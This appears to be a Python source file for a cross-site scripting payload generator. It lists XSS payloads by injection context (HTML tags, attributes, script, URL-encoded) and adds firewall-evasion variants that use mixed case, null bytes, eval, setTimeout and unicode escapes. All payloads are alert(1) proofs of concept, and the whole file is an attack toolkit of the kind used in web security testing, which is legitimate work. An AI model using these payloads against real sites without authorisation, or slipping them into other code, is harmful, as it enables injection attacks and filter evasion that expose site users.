class PayloadGenerator:
    def __init__(self):
        self.payloads = {
            'html': [
                '<script>alert(1)</script>',
                '<img src=x onerror=alert(1)>',
                '<svg/onload=alert(1)>',
                '<body/onload=alert(1)>',
                '<iframe src="javascript:alert(1)">'
            ],
            'attribute': [
                '" onmouseover="alert(1)"',
                '" onfocus="alert(1)" autofocus',
                '" onclick="alert(1)"',
                '" onerror="alert(1)" src=x',
                '" onload="alert(1)"'
            ],
            'script': [
                ';alert(1);',
                ';alert(1)//',
                ';alert(1)/*',
                '||alert(1)',
                '&&alert(1)'
            ],
            'url': [
                '%3Cscript%3Ealert(1)%3C/script%3E',
                '%22%20onmouseover=%22alert(1)%22',
                '%3Cimg%20src=x%20onerror=alert(1)%3E'
            ]
        }
        
        self.waf_bypass_payloads = [
            '<ScRiPt>alert(1)</ScRiPt>',
            '<scr%00ipt>alert(1)</scr%00ipt>',
            '<script>eval("alert(1)")</script>',
            '<script>setTimeout("alert(1)")</script>',
            '<script>\\u0061lert(1)</script>',
            '<img src=x onerror=\\u0061lert(1)>'
        ]
    
    def generate_for_context(self, context):
        """Generate payloads for specific context"""
        return self.payloads.get(context, [])
    
    def generate_waf_bypass(self):
        """Generate WAF bypass payloads"""
        return self.waf_bypass_payloads
    
    def generate_all(self):
        """Generate all payloads"""
        all_payloads = []
        for context, payloads in self.payloads.items():
            all_payloads.extend(payloads)
        all_payloads.extend(self.waf_bypass_payloads)
        return all_payloads
